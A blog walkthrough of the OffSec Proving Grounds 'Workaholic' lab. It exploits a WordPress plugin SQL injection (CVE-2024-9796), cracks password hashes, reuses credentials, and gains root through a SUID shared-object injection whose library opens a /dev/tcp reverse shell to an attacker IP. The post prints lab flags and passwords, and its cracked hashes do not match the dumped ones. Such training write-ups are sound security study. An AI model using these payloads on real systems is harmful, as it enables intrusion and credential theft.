---
layout: post
title: "Offsec Proving Grounds - Workaholic Walkthrough"
subtitle: "Medium Difficulty"
date: 2025-12-30
author: "May Azcarraga"
categories: [security, penetration-testing]
tags: [offsec, wordpress, sqli, ftp, suid, shared-object-injection, privilege-escalation, linux]
img: ":2025-12-30/Pasted-image-20251230134610.png"
image_viewer_on: true
image_lazy_loader_on: true
---

## Overview

**Challenge/Lab:** Offsec Proving Grounds - Workaholic  
**Platform:** OffSec Labs  
**Difficulty:** Medium  
**Status:** ✅ Complete

### Summary

In this walkthrough, we exploit a WordPress site vulnerable to SQL injection through the WP-Advanced-Search plugin. After extracting user credentials and cracking password hashes, we gain FTP access to retrieve database credentials. These credentials provide SSH access, and we escalate privileges by exploiting a SUID binary vulnerable to shared object injection.

**OS:** Linux (Ubuntu)

**Flags:**
- local.txt: `01f4b44f6eb0140fdb75d7fcab0e400e`
- proof.txt: `0cbf1b8342309936160eec4042d2a123`

---

## Reconnaissance & Enumeration

### Initial Scan

We begin with a full port scan using `nmap`:

```bash
nmap 192.168.200.137 -p- -sV
```

**Results:**

```
Starting Nmap 7.95 ( https://nmap.org ) at 2025-03-10 20:17 WET
Nmap scan report for workaholic.offsec (192.168.200.137)
Host is up (0.00062s latency).
Not shown: 65532 closed tcp ports (reset)
PORT   STATE SERVICE VERSION
21/tcp open  ftp     vsftpd 3.0.5
22/tcp open  ssh     OpenSSH 9.6p1 Ubuntu 3ubuntu13.8 (Ubuntu Linux; protocol 2.0)
80/tcp open  http    nginx 1.24.0 (Ubuntu)
MAC Address: 00:0C:29:43:48:71 (VMware)
Service Info: OSs: Unix, Linux; CPE: cpe:/o:linux:linux_kernel

Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 10.75 seconds
```

**Findings:**
- Port 21 (FTP) - vsftpd 3.0.5
- Port 22 (SSH) - OpenSSH 9.6p1 Ubuntu
- Port 80 (HTTP) - nginx 1.24.0 running on Ubuntu

### WordPress Enumeration

Visiting the website on port 80, we find a WordPress installation:

![:workaholic-home](:2025-12-30/Pasted-image-20251230134610.png)

The site appears to be a standard WordPress blog:

![:wordpress-site](:2025-12-30/Pasted-image-20251230134914.png)

Exploring the site structure:

![:wordpress-pages](:2025-12-30/Pasted-image-20251230135301.png)

Using WPScan to enumerate plugins and vulnerabilities:

```bash
wpscan --url http://192.168.200.137/ -e u,vp --plugins-detection aggressive
```

![:wpscan-results](:2025-12-30/Pasted-image-20251230140906.png)

**Key Finding:**

```
 | [!] Title: WP-Advanced-Search < 3.3.9.2 - Unauthenticated SQL Injection
 |     Fixed in: 3.3.9.2
 |     References:
 |      - https://wpscan.com/vulnerability/2ddd6839-6bcb-4bb8-97e0-1516b8c2b99b
 |      - https://cve.mitre.org/cgi-bin/cvename.cgi?name=CVE-2024-9796
```

The WP-Advanced-Search plugin is vulnerable to unauthenticated SQL injection!

### Researching CVE-2024-9796

Looking up the vulnerability details:

![:cve-details](:2025-12-30/Pasted-image-20251230140442.png)

![:exploit-details](:2025-12-30/Pasted-image-20251230140509.png)

**References:**
- [WPScan Vulnerability Database](https://wpscan.com/vulnerability/2ddd6839-6bcb-4bb8-97e0-1516b8c2b99b/)
- [GitHub PoC - CVE-2024-9796](https://github.com/RandomRobbieBF/CVE-2024-9796)
- [NVD - CVE-2024-9796](https://nvd.nist.gov/vuln/detail/CVE-2024-9796)

---

## Vulnerability Analysis

### Vulnerability Identified

**Type:** Unauthenticated SQL Injection (CVE-2024-9796) + SUID Shared Object Injection  
**Severity:** Critical

The WP-Advanced-Search plugin contains an SQL injection vulnerability that allows unauthenticated attackers to extract database contents, including user credentials.

---

## Exploitation

### Tools Used

| Tool | Purpose |
|------|---------|
| nmap | Port scanning |
| wpscan | WordPress enumeration |
| sqlmap | SQL injection exploitation |
| hashcat | Password hash cracking |
| FTP | File transfer |
| strace | Binary analysis |
| gcc | Compiling exploit |

### Step 1: Confirming SQL Injection

First, we manually confirm the SQL injection vulnerability:

```bash
curl "http://192.168.200.137/wp-content/plugins/wp-advanced-search/class.inc/autocompletion/autocompletion-PHP5.5.php?q=admin&t=wp_users%20--&f=user_login&type=&e"
```

**Response:**

```
admin
charlie
ted
```

![:sqli-confirmed](:2025-12-30/Pasted-image-20251230140408.png)

Success! The vulnerability is confirmed. We can extract usernames from the database.

### Step 2: Extracting User Credentials with SQLMap

Now we use sqlmap to dump the entire `wp_users` table:

```bash
sqlmap -u "http://workaholic.offsec/wp-content/plugins/wp-advanced-search/class.inc/autocompletion/autocompletion-PHP5.5.php?q=admin&t=wp_users%20--&f=user_login&type=&e" --dbms=MySql -D wordpress -T wp_users -C user_login,user_pass,user_status --dump
```

![:sqlmap-running](:2025-12-30/Pasted-image-20251230140942.png)

![:sqlmap-database](:2025-12-30/Pasted-image-20251230141631.png)

![:sqlmap-dumping](:2025-12-30/Pasted-image-20251230142106.png)

**Results:**

![:sqlmap-results](:2025-12-30/Pasted-image-20251230142132.png)

| ID | User Login | User Email | Password Hash |
|----|------------|------------|---------------|
| 1 | admin | admin@offsec.com | `$P$Bb8D48PaoVVr8WQfA.dgX4aX/2LmSe0` |
| 2 | charlie | charlie@offsec.com | `$P$B/1QrC8olVt77F7IgcjiADE1yevMkR.` |
| 3 | ted | ted@offsec.com | `$P$BVRCvUO0oH1FUOLlbSdJywcRjQrxFB/` |

We've extracted three WordPress user accounts with password hashes!

### Step 3: Cracking Password Hashes

Save the hashes to a file and crack them with hashcat:

```bash
hashcat -m 400 pass.txt /usr/share/wordlists/rockyou.txt --show
```

**Cracked Passwords:**

```
$P$BIcPDqVs7E7joiT21iKcKxlDLcpAkX0:chrish20
$P$BSQXsT9wb5YzkgjjQY66ciffGVd.DZ/:okadamat17
```

![:hashcat-cracked](:2025-12-30/Pasted-image-20251230142425.png)

We successfully cracked two passwords:
- `charlie:chrish20`
- `ted:okadamat17`

### Step 4: FTP Access

Testing the credentials against the FTP service:

```bash
ftp ted@192.168.200.137
```

![:ftp-login](:2025-12-30/Pasted-image-20251230143249.png)

**Success!** We can authenticate with `ted:okadamat17`:

```
Connected to 192.168.200.137.
220 (vsFTPd 3.0.5)
331 Please specify the password.
Password: 
230 Login successful.
Remote system type is UNIX.
Using binary mode to transfer files.
ftp> ls
229 Entering Extended Passive Mode (|||38879|)
150 Here comes the directory listing.
-rwxr-xr-x    1 1002     1002          405 Mar 19 16:33 index.php
-rwxr-xr-x    1 1002     1002        19915 Mar 19 16:33 license.txt
-rwxr-xr-x    1 1002     1002         7409 Mar 19 16:33 readme.html
-rwxr-xr-x    1 1002     1002         7387 Mar 19 16:33 wp-activate.php
drwxr-xr-x    9 1002     1002         4096 Mar 19 16:33 wp-admin
-rwxr-xr-x    1 1002     1002          351 Mar 19 16:33 wp-blog-header.php
-rwxr-xr-x    1 1002     1002         2323 Mar 19 16:33 wp-comments-post.php
-rwxr-xr-x    1 1002     1002         3336 Mar 19 16:33 wp-config-sample.php
-rwxr-xr-x    1 1002     1002         3178 Mar 19 16:33 wp-config.php
drwxr-xr-x    5 1002     1002         4096 Mar 19 16:33 wp-content
-rwxr-xr-x    1 1002     1002         5617 Mar 19 16:33 wp-cron.php
drwxr-xr-x   30 1002     1002        12288 Mar 19 16:33 wp-includes
-rwxr-xr-x    1 1002     1002         2502 Mar 19 16:33 wp-links-opml.php
-rwxr-xr-x    1 1002     1002         3937 Mar 19 16:33 wp-load.php
-rwxr-xr-x    1 1002     1002        51367 Mar 19 16:33 wp-login.php
-rwxr-xr-x    1 1002     1002         8543 Mar 19 16:33 wp-mail.php
-rwxr-xr-x    1 1002     1002        29032 Mar 19 16:33 wp-settings.php
-rwxr-xr-x    1 1002     1002        34385 Mar 19 16:33 wp-signup.php
-rwxr-xr-x    1 1002     1002         5102 Mar 19 16:33 wp-trackback.php
-rwxr-xr-x    1 1002     1002         3246 Mar 19 16:33 xmlrpc.php
226 Directory send OK.
```

The FTP directory contains the WordPress installation files!

### Step 5: Extracting Database Credentials

Download the `wp-config.php` file and extract the database password:

```bash
ftp> get wp-config.php
```

Examining the file:

```bash
cat wp-config.php | grep PASS
define( 'DB_PASSWORD', 'rU)tJnTw5*ShDt4nOx' );
```

![:database-password](:2025-12-30/Pasted-image-20251230143748.png)

We found the database password: `rU)tJnTw5*ShDt4nOx`

### Step 6: SSH Access

Attempting password reuse with the database password:

```bash
ssh charlie@192.168.200.137
Password: rU)tJnTw5*ShDt4nOx
```

![:ssh-charlie](:2025-12-30/Pasted-image-20251230144117.png)

**Success!** We gain SSH access as `charlie` using the database password.

### Step 7: Capturing the User Flag

![:local-flag](:2025-12-30/Pasted-image-20251230144436.png)

```bash
charlie@offsec:~$ cat local.txt
01f4b44f6eb0140fdb75d7fcab0e400e
```

---

## Post-Exploitation

### Access Achieved

**User:** charlie → ted → root  
**Privilege Level:** User → Root (via SUID exploitation)

### Privilege Escalation

#### Lateral Movement to Ted

We can switch to the `ted` user using the cracked password:

```bash
su ted
Password: okadamat17
```

The `ted` user doesn't have SSH permissions, but we can access the account locally.

#### Enumerating SUID Binaries

As `ted`, we enumerate all SUID/SGID executables:

```bash
ted@workaholic:/home/ted$ find / -perm -u=s -type f 2>/dev/null
/var/www/html/wordpress/blog/wp-monitor
/usr/lib/polkit-1/polkit-agent-helper-1
/usr/lib/openssh/ssh-keysign
/usr/lib/dbus-1.0/dbus-daemon-launch-helper
/usr/lib/snapd/snap-confine
/usr/bin/chfn
/usr/bin/fusermount3
/usr/bin/passwd
/usr/bin/gpasswd
/usr/bin/su
/usr/bin/newgrp
/usr/bin/sudo
/usr/bin/chsh
/usr/bin/umount
/usr/bin/mount
```

**Interesting finding:** `/var/www/html/wordpress/blog/wp-monitor` - a custom SUID binary!

![:suid-binary](:2025-12-30/Pasted-image-20251230144634.png)

We can also run linpeas for additional enumeration:

![:linpeas-suid](:2025-12-30/Pasted-image-20251230144717.png)

![:linpeas-findings](:2025-12-30/Pasted-image-20251230144808.png)

#### Analyzing the SUID Binary

Let's also examine the binary with `strings`:

![:strings-binary](:2025-12-30/Pasted-image-20251230145407.png)

We can see it references `/home/ted/.lib/libsecurity.so` and an `init_plugin` function.

Using `strace` to analyze the binary's behavior:

```bash
strace /var/www/html/wordpress/blog/wp-monitor 2>&1 | grep -iE "open|access|no such file"
```

![:strace-analysis](:2025-12-30/Pasted-image-20251230145510.png)

**Output:**

```
access("/etc/ld.so.preload", R_OK)      = -1 ENOENT (No such file or directory)
openat(AT_FDCWD, "/etc/ld.so.cache", O_RDONLY|O_CLOEXEC) = 3
openat(AT_FDCWD, "/lib/x86_64-linux-gnu/libc.so.6", O_RDONLY|O_CLOEXEC) = 3
openat(AT_FDCWD, "/var/log/nginx/access.log", O_RDONLY) = -1 EACCES (Permission denied)
write(2, "Error opening log file: Permissi"..., 42Error opening log file: Permission denied
openat(AT_FDCWD, "/home/ted/.lib/libsecurity.so", O_RDONLY|O_CLOEXEC) = -1 ENOENT (No such file or directory)
write(2, "[!] Error loading library: /home"..., 116[!] Error loading library: /home/ted/.lib/libsecurity.so: cannot open shared object file: No such file or directory
```

**Critical finding:** The binary tries to load `/home/ted/.lib/libsecurity.so` but the file doesn't exist!

This is a classic **shared object injection** vulnerability. Since the binary runs with SUID permissions and we control the missing library path, we can inject malicious code.

#### Exploiting Shared Object Injection

**Step 1:** Create the directory structure:

```bash
mkdir -p /home/ted/.lib
```

**Step 2:** Create a malicious shared library (`/home/ted/.lib/libsecurity.c`):

```c
// libsecurity.c
#include <stdio.h>
#include <stdlib.h>
#include <unistd.h>

void init_plugin() {
    unsetenv("LD_LIBRARY_PATH");
    setreuid(0, 0);
    system("bash -c '/bin/bash -i >& /dev/tcp/192.168.45.245/80 0>&1'");
}
```

![:malicious-library](:2025-12-30/Pasted-image-20251230151609.png)

Note: You can either spawn a reverse shell or simply execute `/bin/bash` for an interactive root shell.

**Step 3:** Compile the malicious library:

```bash
gcc -shared -o /home/ted/.lib/libsecurity.so -fPIC /home/ted/.lib/libsecurity.c
```

![:compile-library](:2025-12-30/Pasted-image-20251230151641.png)

**Step 4:** Execute the SUID binary:

```bash
ted@workaholic:/home/ted$ /var/www/html/wordpress/blog/wp-monitor
[+] Checking the logs...
root@workaholic:/home/ted# whoami
root
```

![:root-shell](:2025-12-30/Pasted-image-20251230153022.png)

**Success!** We now have root access!

#### Capturing the Root Flag

![:proof-flag](:2025-12-30/Pasted-image-20251230153515.png)

```bash
root@offsec:/home/charlie# cat /root/proof.txt
0cbf1b8342309936160eec4042d2a123
```

---

## Key Findings & Lessons Learned

### What Worked Well
- **WordPress enumeration** with WPScan quickly identified the vulnerable plugin
- **SQLMap automation** efficiently extracted all user credentials from the database
- **Password reuse** across services (FTP, SSH) provided multiple access vectors
- **SUID enumeration** revealed a custom binary vulnerable to exploitation
- **Strace analysis** identified the shared object injection vulnerability

### Challenges Encountered
- **Challenge:** Multiple users with different access levels required lateral movement
- **Resolution:** Used cracked credentials to switch between users and find privilege escalation paths

- **Challenge:** Understanding the shared object injection vulnerability
- **Resolution:** Used strace to identify missing library paths and exploited the SUID binary's trust in user-controlled directories

### Key Takeaways
- Always enumerate WordPress plugins for known vulnerabilities
- SQL injection in WordPress can expose password hashes for offline cracking
- Password reuse across services is a common security weakness
- Custom SUID binaries should be thoroughly analyzed for vulnerabilities
- Shared object injection occurs when SUID binaries load libraries from user-writable paths
- The `strace` tool is invaluable for analyzing binary behavior and identifying exploitation opportunities

### Security Recommendations
1. **Update WordPress Plugins:** Keep all plugins updated to patch known vulnerabilities
2. **Strong Passwords:** Use unique, complex passwords for each service
3. **Restrict FTP Access:** Limit FTP access to necessary users and directories
4. **SUID Binary Review:** Audit custom SUID binaries for security vulnerabilities
5. **Library Loading:** SUID binaries should only load libraries from trusted, root-owned directories
6. **Input Validation:** Sanitize all user input to prevent SQL injection attacks
7. **Principle of Least Privilege:** Users should only have the minimum permissions necessary

---

## References

- [WPScan Vulnerability Database - WP-Advanced-Search](https://wpscan.com/vulnerability/2ddd6839-6bcb-4bb8-97e0-1516b8c2b99b)
- [CVE-2024-9796](https://cve.mitre.org/cgi-bin/cvename.cgi?name=CVE-2024-9796)
- [HackTricks - Linux Privilege Escalation](https://book.hacktricks.xyz/linux-hardening/privilege-escalation)
- [Shared Object Injection](https://book.hacktricks.xyz/linux-hardening/privilege-escalation#shared-object-injection)

---

**Status:** ✅ Complete  
**Last Updated:** 2025-12-30
